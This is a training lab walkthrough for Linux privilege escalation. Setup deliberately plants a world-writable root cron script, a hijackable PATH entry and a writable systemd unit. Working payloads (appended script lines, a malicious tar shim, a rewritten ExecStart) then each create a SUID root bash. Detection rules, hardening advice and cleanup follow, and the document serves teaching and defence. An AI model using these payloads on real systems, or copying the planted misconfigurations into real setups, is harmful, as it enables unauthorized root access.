# Linux PrivEsc via Cron, PATH and Writable Service

> [!warning] Authorized use only
> Perform this lab **only** against systems you own or are explicitly permitted to test — your own isolated VMs/lab network. Running these techniques against systems without written authorization is illegal. Keep all lab VMs on a host-only / NAT network with no route to production or the internet unless the lab explicitly requires it.

**Module:** 09 · Privilege Escalation · **Difficulty:** Intermediate · **Time:** ~45–75 min

## Objective

Escalate from an unprivileged shell to `root` on a single Linux VM through **three distinct misconfigurations** — a world-writable script executed by a root cron job, a relative-binary call combined with a writable `$PATH` entry, and a world-writable `systemd` service unit — enumerating each vector with `linpeas` before exploiting it. By the end you will recognise how routine scheduling, sloppy `$PATH` handling, and loose unit-file permissions each open a full local-root path, and how a defender detects and closes them.

## Prerequisites

- Basic Linux file permissions (`rwx`, ownership, and how "world-writable" — the trailing `w` in `-rwxrwxrwx` — is dangerous) — see [Linux Privilege Escalation](../README.md).
- Familiarity with cron (`/etc/crontab`, `/etc/cron.d/*`) and `systemd` service units (`.service` files, `systemctl`) — see [Linux Applications and Services Enumeration](../Linux-Applications-and-Services-Enumeration.md).
- Understanding of how the shell resolves commands via `$PATH` when a program is called by its bare name instead of an absolute path.
- A working local shell as a low-privileged user, plus separate root/sudo access to plant the three deliberate misconfigurations.
- Enumeration tooling background — see [Linux Privilege Escalation Enumeration and Analysis Tools](../Linux-Privilege-Escalation-Enumeration-and-Analysis-Tools.md).

## Environment / Setup

**Topology:**

| Role | OS / Version | IP (example) | Purpose |
|---|---|---|---|
| Attacker (host / transfer box) | Kali Linux (latest) | `192.168.56.10` | Serves `linpeas.sh` to the target over HTTP |
| Target VM (`ceh-privesc-01`) | Debian 12 or Ubuntu 22.04 Server | `192.168.56.20` | Root plants three misconfigurations; `lowpriv` exploits each |

**Network:** host-only / internal `vboxnet0` — no production route. The only network use is copying `linpeas.sh` from attacker to target; all three escalations are entirely local to the target.

**Tools required:**

| Tool | Purpose | Source |
|---|---|---|
| `linpeas.sh` | Automated privilege-escalation enumeration | https://github.com/peass-ng/PEASS-ng |
| `pspy` (optional) | Watch cron/root processes fire without root | https://github.com/DominicBreuker/pspy |
| coreutils / `systemctl` | Manual enumeration and exploitation | pre-installed |

**Setup steps (run as root on `ceh-privesc-01` — this creates the three deliberate vulnerabilities):**

```bash
# 0. Create the low-privileged user you will exploit *from*
useradd -m -s /bin/bash lowpriv
echo 'lowpriv:Password123!' | chpasswd

#####################################################################
# VECTOR 1 — world-writable script run by a ROOT cron job
#####################################################################
# A "maintenance" script owned by root but writable by everyone,
# invoked every minute by root's crontab.
cat > /opt/backup.sh <<'EOF'
#!/bin/bash
# nightly maintenance placeholder
/usr/bin/rsync -a /var/www/ /var/backups/www/ 2>/dev/null
EOF
chown root:root /opt/backup.sh
chmod 777 /opt/backup.sh          # <-- the flaw: world-writable

# Root cron entry that runs the writable script every minute
echo '* * * * * root /opt/backup.sh' > /etc/cron.d/backup
chmod 644 /etc/cron.d/backup

#####################################################################
# VECTOR 2 — relative binary + writable $PATH directory
#####################################################################
# A root cron job that calls a program by BARE NAME ("tar"), and a
# directory that appears EARLY in that job's PATH which lowpriv can write.
mkdir -p /opt/scripts
cat > /opt/scripts/collect.sh <<'EOF'
#!/bin/bash
cd /var/log
tar -czf /var/backups/logs.tar.gz .   # <-- 'tar' called by bare name
EOF
chown root:root /opt/scripts/collect.sh
chmod 755 /opt/scripts/collect.sh

# Cron job with a PATH whose FIRST entry is writable by lowpriv
cat > /etc/cron.d/logcollect <<'EOF'
PATH=/home/lowpriv/bin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
* * * * * root /opt/scripts/collect.sh
EOF
chmod 644 /etc/cron.d/logcollect
mkdir -p /home/lowpriv/bin
chown lowpriv:lowpriv /home/lowpriv/bin   # <-- the flaw: attacker owns a PATH dir searched before /bin

#####################################################################
# VECTOR 3 — world-writable systemd service unit
#####################################################################
cat > /etc/systemd/system/sysmon.service <<'EOF'
[Unit]
Description=Lab system monitor

[Service]
Type=oneshot
ExecStart=/usr/local/bin/sysmon.sh

[Install]
WantedBy=multi-user.target
EOF
cat > /usr/local/bin/sysmon.sh <<'EOF'
#!/bin/bash
echo "sysmon: $(date)" >> /var/log/sysmon.log
EOF
chmod 755 /usr/local/bin/sysmon.sh
chmod 666 /etc/systemd/system/sysmon.service   # <-- the flaw: world-writable unit
systemctl daemon-reload
systemctl enable sysmon.service

echo '[setup] done — three vectors planted'
```

> [!note] Snapshot first
> Take a VM snapshot now (named `clean`) so you can revert in *Cleanup*. In VirtualBox: `VBoxManage snapshot "ceh-privesc-01" take clean`.

## Walkthrough

> [!note] Guidance
> Everything below is done **as `lowpriv`**, with no sudo rights. Each of the three sections is an independent escalation — after landing root, exit back to `lowpriv` (or revert to the snapshot) before practising the next vector.

### 1. Drop to the low-privileged user and stage linpeas

```bash
su - lowpriv
id
```

```text
uid=1001(lowpriv) gid=1001(lowpriv) groups=1001(lowpriv)
```

You are `uid=1001` with no sudo and no special groups — a genuine unprivileged foothold. Pull `linpeas.sh` from the attacker box (which is serving it) and run it:

```bash
# On the attacker (192.168.56.10), from the dir holding linpeas.sh:
#   python3 -m http.server 8000
# On the target, as lowpriv:
cd /tmp
curl -s -o linpeas.sh http://192.168.56.10:8000/linpeas.sh
chmod +x linpeas.sh
./linpeas.sh -q 2>/dev/null | tee /tmp/linpeas.out
```

linpeas prints a long report. The sections that matter for this lab are **"Cron jobs"**, **"Analyzing .service files / writable"**, and its `$PATH` / writable-folder warnings. Focus your review there.

---

### 2. Vector 1 — world-writable script run by root cron

**Enumerate.** linpeas lists scheduled jobs and flags writable paths within them:

```bash
grep -A15 -i "cron" /tmp/linpeas.out
```

```text
╔══════════╣ Cron jobs
/etc/cron.d/backup:
* * * * * root /opt/backup.sh
...
╔══════════╣ Analyzing writable files inside cron
/opt/backup.sh (Writable file inside a cron job)   <-- highlighted
```

Confirm the finding manually — the script is owned by root but world-writable, and root runs it every minute:

```bash
cat /etc/cron.d/backup
ls -l /opt/backup.sh
```

```text
* * * * * root /opt/backup.sh
-rwxrwxrwx 1 root root 118 Jul 23 09:10 /opt/backup.sh
```

The `rwxrwxrwx` mode means **any** user can rewrite the file, yet cron runs it as `root`. That is a direct root-code-execution primitive.

**Exploit.** Append a payload that makes a root-owned SUID copy of bash. Appending (`>>`) rather than overwriting keeps the script's original behaviour, which is stealthier and avoids breaking the "maintenance" job:

```bash
cat >> /opt/backup.sh <<'EOF'
cp /bin/bash /tmp/rootbash
chown root:root /tmp/rootbash
chmod 4755 /tmp/rootbash
EOF
```

Wait for the next minute boundary for root's cron to fire, then use the SUID bash. `bash -p` keeps the elevated `euid`:

```bash
# wait up to ~60s for cron to run, then:
ls -l /tmp/rootbash          # should appear, root-owned, mode -rwsr-xr-x
/tmp/rootbash -p
id
```

```text
-rwsr-xr-x 1 root root 1265648 Jul 23 09:12 /tmp/rootbash
bash-5.2# id
uid=1001(lowpriv) gid=1001(lowpriv) euid=0(root) groups=1001(lowpriv)
```

You now have `euid=0`. Exit this root shell (`exit`) before moving on.

> [!tip] Watch it fire without waiting blindly
> Run `pspy64` in another `lowpriv` shell to *see* the root cron process launch `/opt/backup.sh` in real time, confirming the job runs as UID 0.

---

### 3. Vector 2 — relative binary + writable `$PATH` hijack

**Enumerate.** The `collect.sh` script itself is *not* writable, but it calls `tar` by bare name, and the cron job's `PATH` starts with a directory `lowpriv` owns:

```bash
cat /etc/cron.d/logcollect
cat /opt/scripts/collect.sh
ls -ld /home/lowpriv/bin
```

```text
PATH=/home/lowpriv/bin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
* * * * * root /opt/scripts/collect.sh
---
#!/bin/bash
cd /var/log
tar -czf /var/backups/logs.tar.gz .
---
drwxr-xr-x 2 lowpriv lowpriv 4096 Jul 23 09:10 /home/lowpriv/bin
```

Because `/home/lowpriv/bin` is **searched before** `/usr/bin`, and `tar` is invoked without an absolute path, a `tar` we drop there wins the name resolution — and root's cron runs it. linpeas flags the writable PATH entry:

```bash
grep -Ei "writable.*path|PATH=" /tmp/linpeas.out | head
```

```text
[+] PATH variable: writable folder /home/lowpriv/bin found in a root cron PATH
```

**Exploit.** Plant a malicious `tar` shim that grants root, then chains to the real `tar` so the legitimate backup still succeeds:

```bash
cat > /home/lowpriv/bin/tar <<'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootbash2
chmod 4755 /tmp/rootbash2
# hand off to the real tar so the job's output looks normal
exec /usr/bin/tar "$@"
EOF
chmod +x /home/lowpriv/bin/tar
```

Wait for the next minute, then use the SUID bash the shim created:

```bash
# wait up to ~60s
ls -l /tmp/rootbash2
/tmp/rootbash2 -p
id
```

```text
-rwsr-xr-x 1 root root 1265648 Jul 23 09:14 /tmp/rootbash2
bash-5.2# id
uid=1001(lowpriv) gid=1001(lowpriv) euid=0(root) groups=1001(lowpriv)
```

Root again — this time without ever writing to a root-owned file. Exit before the next vector.

---

### 4. Vector 3 — world-writable systemd service unit

**Enumerate.** linpeas checks `.service` file permissions and flags writable units:

```bash
grep -B1 -A3 -i "service files" /tmp/linpeas.out
```

```text
╔══════════╣ Analyzing .service files
/etc/systemd/system/sysmon.service is writable   <-- highlighted
```

Confirm manually — the unit file is world-writable (`-rw-rw-rw-`), and `systemctl` runs the service as root:

```bash
ls -l /etc/systemd/system/sysmon.service
systemctl cat sysmon.service | head -5
```

```text
-rw-rw-rw- 1 root root 148 Jul 23 09:10 /etc/systemd/system/sysmon.service
# /etc/systemd/system/sysmon.service
[Unit]
Description=Lab system monitor
[Service]
Type=oneshot
```

**Exploit.** Rewrite `ExecStart` to run our payload, then reload and start the unit. Whether `lowpriv` can trigger the restart depends on policy — check both paths:

```bash
# Rewrite ExecStart to grant root (Type=oneshot keeps it simple)
cat > /etc/systemd/system/sysmon.service <<'EOF'
[Unit]
Description=Lab system monitor

[Service]
Type=oneshot
ExecStart=/bin/bash -c 'cp /bin/bash /tmp/rootbash3; chmod 4755 /tmp/rootbash3'

[Install]
WantedBy=multi-user.target
EOF
```

Trigger it. If `lowpriv` lacks rights to `systemctl start`, the service still runs its new `ExecStart` as root at the next boot / daemon activation because it is `enabled`:

```bash
# Path A — if polkit/sudo allows lowpriv to manage it:
systemctl daemon-reload 2>/dev/null && systemctl start sysmon.service 2>/dev/null

# Path B — otherwise reboot the box (it is enabled, WantedBy=multi-user.target):
#   the unit fires as root on the next multi-user boot.

ls -l /tmp/rootbash3
/tmp/rootbash3 -p
id
```

```text
-rwsr-xr-x 1 root root 1265648 Jul 23 09:16 /tmp/rootbash3
bash-5.2# id
uid=1001(lowpriv) gid=1001(lowpriv) euid=0(root) groups=1001(lowpriv)
```

Root for the third time — via a service unit the OS trusted but let anyone rewrite.

> [!note] Why a writable unit is enough
> A `.service` file dictates *what command runs as root*. Write access to that file is write access to root's next action — no need to touch the binary it points at.

## Expected Result

> [!success] Proof of success
> Starting each time as unprivileged `lowpriv` (`uid=1001`), you obtain a shell whose effective UID is `0` via **three independent misconfigurations** — the writable cron script, the `$PATH`/relative-binary hijack, and the writable systemd unit. Each yields a root-owned SUID bash you can invoke on demand.

```text
bash-5.2# id
uid=1001(lowpriv) gid=1001(lowpriv) euid=0(root) groups=1001(lowpriv)
bash-5.2# whoami
root
bash-5.2# head -n1 /etc/shadow
root:$6$rounds=...:19560:0:99999:7:::
```

Reading `/etc/shadow` (root-only) confirms full local root on all three paths.

## Detection & Blue-Team

> [!note] Guidance
> How a defender sees this attack — the other half of every offensive lab.

- **Telemetry / log sources:** `cron` logs to `/var/log/syslog` (Debian/Ubuntu) or `journalctl -u cron` — each root job execution is recorded (`CRON[pid]: (root) CMD (/opt/backup.sh)`). `systemd` records unit reloads/starts (`journalctl -u sysmon.service`, `systemctl status`). Linux `auditd` `EXECVE`/`SYSCALL` records show the child process tree — e.g. a root cron spawning `bash` that copies `/bin/bash` and `chmod 4755`. Filesystem-integrity tooling (AIDE/Tripwire) records the world-writable `/opt/backup.sh`, the new `/home/lowpriv/bin/tar`, and the modified `sysmon.service`.
- **Detection ideas:**
  - **Writable-in-cron:** alert when any file referenced by `/etc/crontab`, `/etc/cron.d/*`, or a user crontab is group/world-writable or owned by a non-root user. An auditd watch catches tampering: `-w /opt/backup.sh -p wa -k cron_script` and `-w /etc/cron.d/ -p wa -k cron_conf`.
  - **PATH hijack:** flag root cron/service jobs whose `PATH` contains a user-writable directory (`/home/*`, `/tmp`, `/var/tmp`), and any new executable named after a system tool (`tar`, `cp`, `ip`, `systemctl`) appearing under a home directory. Auditd: `-a always,exit -F arch=b64 -S execve -F euid=0 -F exe=/home/lowpriv/bin/tar -k path_hijack`.
  - **Writable unit / new SUID:** watch unit directories with `-w /etc/systemd/system/ -p wa -k unit_change`, and alert on any new SUID root file, especially under `/tmp`: `-a always,exit -F arch=b64 -S chmod,fchmod,fchmodat -F auid>=1000 -k suid_change`. A `find / -perm -4000 -type f 2>/dev/null` baseline diff catches `/tmp/rootbash*`.
- **Mitigation / hardening:** Scripts run by root cron/systemd must be **root-owned and not group/world-writable** (`chmod 755`, `chown root:root`); their parent directories too. Never rely on relative binary names in privileged jobs — call absolute paths (`/usr/bin/tar`) and set a minimal, root-only `PATH` at the top of each script (`PATH=/usr/sbin:/usr/bin:/sbin:/bin`). Keep `.service` unit files `root:root 0644` (or `0640`). Mount `/tmp`, `/home`, `/var/tmp` with `nosuid` to neuter the SUID-bash trick. Baseline SUID binaries and cron/unit files with AIDE and alert on drift.

## Cleanup

- Revert the target VM to the `clean` snapshot, **or** run the teardown below.
- Remove all planted misconfigurations, the exploit artifacts, and the lab user.

```bash
# Run as root on ceh-privesc-01
# Vector 1
rm -f /etc/cron.d/backup /opt/backup.sh
# Vector 2
rm -f /etc/cron.d/logcollect /opt/scripts/collect.sh
rm -rf /opt/scripts
# Vector 3
systemctl disable --now sysmon.service 2>/dev/null
rm -f /etc/systemd/system/sysmon.service /usr/local/bin/sysmon.sh /var/log/sysmon.log
systemctl daemon-reload
# Exploit artifacts
rm -f /tmp/rootbash /tmp/rootbash2 /tmp/rootbash3 /tmp/linpeas.sh /tmp/linpeas.out
rm -rf /home/lowpriv/bin
# Lab user
userdel -r lowpriv
# Verify no rogue SUID binaries remain
find / -perm -4000 -type f 2>/dev/null
```

VirtualBox snapshot revert:

```bash
VBoxManage snapshot "ceh-privesc-01" restore clean
```

## Troubleshooting

| Symptom | Likely cause | Fix |
|---|---|---|
| Cron job never fires; `/tmp/rootbash` never appears | `cron`/`crond` service not running, or `/etc/cron.d` file has wrong perms/format | `systemctl status cron` (Debian) / `crond` (RHEL); `/etc/cron.d` entries **must** include the user field (`* * * * * root …`) and be mode `644`, owned root |
| `/tmp/rootbash -p` gives a shell that is still `euid=1001` | `/tmp` mounted `nosuid`, or the copy wasn't chmod'd `4755` as root | Confirm the cron payload ran as root (`ls -l /tmp/rootbash` shows the `s` bit); if `/tmp` is `nosuid`, target another payload dir or use a reverse shell instead of SUID bash |
| PATH-hijack `tar` shim ignored | The job's `PATH` doesn't actually place your dir first, or the shim isn't executable | Re-check `cat /etc/cron.d/logcollect`; ensure `/home/lowpriv/bin` is the first `PATH` entry and `chmod +x /home/lowpriv/bin/tar` |
| `systemctl start sysmon.service` → "Access denied" as lowpriv | Normal — polkit doesn't let unprivileged users start it | Use **Path B**: the unit is `enabled`, so it runs your `ExecStart` as root on the next reboot; or wait for its normal trigger |
| linpeas doesn't flag the writable unit/cron | Older linpeas build, or output truncated | Pull the latest `linpeas.sh` from PEASS-ng releases; verify manually with `ls -l` on the unit/script files |

## References

- HackTricks — Linux Privilege Escalation, Cron jobs: https://book.hacktricks.wiki/en/linux-hardening/privilege-escalation/index.html#cron-jobs
- HackTricks — Linux PrivEsc, writable `.service` / systemd: https://book.hacktricks.wiki/en/linux-hardening/privilege-escalation/index.html#services
- PayloadsAllTheThings — Linux Privilege Escalation (Cron / PATH / systemd): https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Linux%20-%20Privilege%20Escalation.md
- PEASS-ng / linpeas: https://github.com/peass-ng/PEASS-ng
- pspy — unprivileged process snooping: https://github.com/DominicBreuker/pspy
- `man 5 crontab`, `man 5 systemd.service`, `man 8 systemd.exec`

## Related

- ROADMAP — where this lab fits in the curriculum
- [Linux Privilege Escalation](../README.md) — the technique area this lab practices
- [Linux Applications and Services Enumeration](../Linux-Applications-and-Services-Enumeration.md) — enumerating cron/services behind this lab
- [Linux Privilege Escalation Enumeration and Analysis Tools](../Linux-Privilege-Escalation-Enumeration-and-Analysis-Tools.md) — the linpeas/pspy tooling used here
- [pspy unprivileged Linux process snooping](../pspy-unprivileged-Linux-process-snooping.md) — watch root cron fire in real time
- [Linux SUID to Root](Linux-SUID-to-Root.md) — sibling lab covering the SUID-binary vector
